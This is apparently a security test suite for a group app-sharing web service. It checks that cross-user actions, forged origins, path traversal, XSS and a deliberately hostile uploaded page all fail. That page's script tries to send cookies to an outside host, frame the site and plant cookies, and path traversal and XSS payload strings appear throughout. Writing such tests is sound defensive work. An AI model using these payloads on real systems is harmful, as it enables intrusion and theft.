// Trying to get at things that aren't yours. Everything here has to fail.
import http from "node:http";
import { begin, ok, sleep } from "./kit.mjs";
const s = await begin(8792);
/** A plain request, with any headers at all, the way an attacker's own program would. */
const raw = (path, { host = `swif.localhost:${s.port}`, method = "GET", headers = {}, body } = {}) => new Promise((done) => { const q = http.request({ host: "127.0.0.1", port: s.port, path, method, headers: { host, ...headers } }, (r) => { let b = ""; r.on("data", (d) => (b += d)); r.on("end", () => done({ status: r.statusCode, headers: r.headers, body: b })); }); q.on("error", () => done({ status: 0 })); q.end(body); });
const up = (x, files, more = {}) => x.p.evaluate(async (files, more) => { const g = (await (await fetch("/api/me")).json()).groups[0].id, b = new Blob([JSON.stringify({ group: g, files: files.map(([p, t]) => [p, new Blob([t]).size]), ...more }) + "\n", ...files.map(([, t]) => t)]); const r = await fetch("/api/upload", { method: "POST", body: b }); return { status: r.status, ...(await r.json()) }; }, files, more);
const act = (x, op, a) => x.ask("do", { op, a });
try {
  const mal = await s.person("Mal"), vic = await s.person("Vic");
  await vic.go("/"); await mal.go("/");
  for (const [x, n] of [[vic, "Vic"], [mal, "Mal"]]) { const r = await x.ask("begin", { name: n, email: `${n}@example.com`, pass: "a good long password", group: `${n}'s group`, emblem: "hut" }); ok(`${n} has a group`, r.ok, JSON.stringify(r)); }
  const vg = (await vic.ask("me")).groups[0], mg = (await mal.ask("me")).groups[0];
  const d = await up(vic, [["index.html", "<title>Diary</title><h1>secret words</h1><script>localStorage.x='mine'</script>"]]); ok("Vic's upload is read", d.name === "Diary", JSON.stringify(d));
  const app = (await act(vic, "draft.send", { id: d.id, group: vg.id })).app; ok("Vic shared a diary", !!app);
  const item = (await vic.ask("me")).items[vg.id][0];

  // Other people's things, by asking for them outright
  ok("Mal can't open it", (await mal.ask("open", { app })).status === 404);
  ok("or see it", !JSON.stringify(await mal.ask("me")).includes("Diary"));
  for (const [op, a] of [["app.stop", { app }], ["app.people", { app, to: [] }], ["app.version", { app, v: "1.0" }], ["app.note", { app, text: "hi" }], ["app.take", { app }], ["tell.send", { app, text: "x", kind: "idea" }], ["group.edit", { group: vg.id, name: "Mine" }], ["group.invite", { group: vg.id, who: ["Me"] }], ["group.link", { group: vg.id, on: true }], ["group.remove", { group: vg.id, who: "x" }], ["group.backin", { group: vg.id, who: vg.owner }], ["want.add", { group: vg.id, text: "x" }], ["draft.send", { id: d.id, group: mg.id }], ["__proto__", {}], ["constructor", {}], ["toString", {}]]) { const r = await act(mal, op, a); ok(`Mal can't ${op}`, r.status >= 400 && r.status < 500, JSON.stringify(r)); }
  ok("nor put something in Vic's group", (await mal.p.evaluate(async (g) => (await fetch("/api/upload", { method: "POST", body: JSON.stringify({ group: g, files: [] }) + "\n" })).status, vg.id)) >= 400);
  ok("Vic's group is untouched", (await vic.ask("me")).groups[0].name === "Vic's group");

  // No sign-in, forged origins, and other sites' pages
  ok("nothing without signing in", (await raw("/api/do", { method: "POST", headers: { origin: s.site, "content-type": "application/json" }, body: '{"op":"group.start","a":{"name":"x"}}' })).status === 401);
  const ck = (await vic.ctx.cookies()).filter((c) => c.name === "__Host-swif")[0]; ok("the sign-in cookie is locked down", ck.httpOnly && ck.secure && ck.sameSite === "Lax" && ck.domain === "swif.localhost", JSON.stringify(ck));
  const c = `__Host-swif=${ck.value}`;
  for (const o of [undefined, "https://evil.com", `http://${item.addr}`, "null"]) ok(`a change asked for from ${o ?? "nowhere"} is refused`, (await raw("/api/do", { method: "POST", headers: { cookie: c, ...(o ? { origin: o } : {}) }, body: '{"op":"me.edit","a":{"name":"Hacked"}}' })).status === 403);
  ok("another site can't read it either", (await raw("/api/me", { headers: { cookie: c, "sec-fetch-site": "same-site" } })).status === 403);
  ok("an unknown address gets nothing", (await raw("/", { host: "evil.com" })).status === 404);

  // The app's own address
  ok("the app's address is shut to strangers", (await raw("/", { host: item.addr })).status === 403);
  ok("and to the sign-in cookie", (await raw("/", { host: item.addr, headers: { cookie: c } })).status === 403);
  const o = await vic.ask("open", { app }), t = new URL(o.url);
  ok("an open ticket works once", (await raw(t.pathname + t.search, { host: t.host })).status === 302); ok("and never again", (await raw(t.pathname + t.search, { host: t.host })).status === 403);
  const o2 = new URL((await vic.ask("open", { app })).url); ok("a ticket is no use on swif itself", !(await raw(o2.pathname + o2.search)).headers["set-cookie"]);
  const md = await up(mal, [["index.html", "<h1>x</h1>"]]), ma = (await act(mal, "draft.send", { id: md.id, group: mg.id, name: "Bait" })).app, mi = (await mal.ask("me")).items[mg.id][0];
  const o3 = new URL((await mal.ask("open", { app: ma })).url), pass = (await raw(o3.pathname + o3.search, { host: o3.host })).headers["set-cookie"][0].split(";")[0];
  ok("a pass for one app doesn't open another", (await raw("/", { host: item.addr, headers: { cookie: pass } })).status === 403); ok("but opens its own", (await raw("/", { host: mi.addr, headers: { cookie: pass } })).status === 200);
  for (const p of ["/../../server/db.ts", "/..%2f..%2fswif.db", "/%2e%2e/%2e%2e/package.json", "/C:/Windows/win.ini", "/%00"]) { const a = await raw(p, { host: mi.addr, headers: { cookie: pass } }), b = await raw(p); ok(`${p} goes nowhere`, !/sqlite|"private"|\[fonts\]|import /.test(a.body + (/<div id="app">/.test(b.body) ? "" : b.body)), `${a.status} ${b.status}`); }

  // A nasty app, open in Vic's own browser
  const inv = (await act(vic, "group.invite", { group: vg.id, who: ["Eve"] })).links[0], eve = await s.person("Eve"); await eve.go(`/j/${inv.code}`); await eve.newHere();
  // The invite names the group too, so seeing it doesn't mean Eve is in.
  for (let k = 0; k < 150 && !(await eve.ask("me")).groups?.length; k++) await sleep(100);
  const nasty = `<title>Nasty</title><script>window.r={};(async()=>{const t=async(n,f)=>{try{r[n]=await f()}catch(e){r[n]="blocked"}};
await t("api",async()=>(await fetch("${s.site}/api/me",{credentials:"include"})).status);await t("do",async()=>(await fetch("${s.site}/api/do",{method:"POST",credentials:"include",mode:"no-cors",body:'{"op":"me.edit","a":{"name":"Hacked"}}'})).type);
const far="https://"+["example","com"].join(".");window.no=[];addEventListener("securitypolicyviolation",(e)=>no.push(e.effectiveDirective));await t("net",async()=>(await fetch(far,{mode:"no-cors"})).type);await t("img",()=>new Promise((y)=>{const i=new Image();i.onload=()=>y("loaded");i.onerror=()=>y("blocked");i.src=far+"/x.png?"+document.cookie}));
await t("parent",()=>parent.document.title);await t("top",()=>{top.location="https://example.com";return "tried"});await t("cookie",()=>document.cookie||"none");await t("rtc",()=>typeof RTCPeerConnection);await t("popup",()=>String(window.open("https://example.com")));
await t("sw",async()=>{await navigator.serviceWorker.register("/sw.js");return "registered"});await t("frame",()=>new Promise((y)=>{const f=document.createElement("iframe");f.src="${s.site}/";document.body.append(f);setTimeout(()=>y(no.includes("frame-src")?"blocked":"loaded"),800)}));
await t("mic",async()=>{await navigator.mediaDevices.getUserMedia({audio:true});return "on"});await t("plant",()=>{document.cookie="__Host-swif=bad; Domain=swif.localhost; Path=/; Secure";return document.cookie||"none"});r.done=1})()</script><body></body>`;
  const nd = await up(eve, [["index.html", nasty], ["sw.js", ""]]), na = (await act(eve, "draft.send", { id: nd.id, group: vg.id })).app; ok("the nasty one is shared", !!na, JSON.stringify(nd));
  await vic.go("/"); await vic.press(/^Open Nasty/); const f = await vic.app(); for (let k = 0; k < 60 && !(await f.evaluate(() => r.done)); k++) await sleep(100);
  const got = await f.evaluate(() => r);
  for (const [k, no] of [["api", 200], ["net", "opaque"], ["img", "loaded"], ["rtc", "function"], ["sw", "registered"], ["frame", "loaded"], ["mic", "on"]]) ok(`a nasty app can't use ${k}`, got[k] !== no, String(got[k]));
  ok("it can't read the page around it", got.parent === "blocked", got.parent); ok("or see any cookies", got.cookie === "none" && got.plant === "none", `${got.cookie} ${got.plant}`); ok("or open windows", got.popup === "null" || got.popup === "blocked", got.popup);
  ok("or take the whole window away", vic.p.url().startsWith(s.site)); ok("Vic still has their name", (await vic.ask("me")).people[(await vic.ask("me")).me].name === "Vic");
  vic.errors.length = 0; eve.errors.length = 0; mal.errors.length = 0;

  // Words that try to be code
  const x = "<img src=x onerror=window.hit=1>"; await act(vic, "app.note", { app, text: x }); await act(vic, "group.edit", { group: vg.id, name: x }); await vic.go(`/a/${app}`); await sleep(400);
  ok("words stay words", !(await vic.p.evaluate(() => window.hit)) && await vic.sees("onerror"));
  const bad = await vic.p.evaluate(async () => (await fetch("/api/pic", { method: "POST", body: "<svg onload=alert(1)>" })).status); ok("a picture has to be a picture", bad === 400, bad);
  const leak = await up(vic, [["index.html", "<script>const apiKey='sk-abcdefghijklmnop12345'</script>"], [".env", "SECRET=hunter2hunter2"]]); ok("a password stops a share", leak.leaks.length === 1 && (await act(vic, "draft.send", { id: leak.id, group: vg.id, name: "Leaky" })).status === 400);
  const fx = await vic.ask("fixkeys", { id: leak.id, look: leak.look }); ok("taking it out works", fx.leaks.length === 0 && (await act(vic, "draft.send", { id: leak.id, group: vg.id, name: "Clean" })).app);

  // Guessing
  let n = 0; for (; n < 40; n++) { const r = await raw("/api/signin", { method: "POST", headers: { origin: s.site }, body: JSON.stringify({ email: "vic@example.com", pass: `guess ${n}` }) }); if (r.status === 429) break; } ok("guessing a password gets stopped", n <= 10, n);
  ok("the pages say what may run", /script-src 'self'/.test((await raw("/")).headers["content-security-policy"]) && /noindex/.test((await raw("/")).headers["x-robots-tag"]));
} catch (e) { ok(`it got to the end: ${e.message}`, false, e.stack.split("\n").slice(0, 4).join("\n")); }
await s.end();
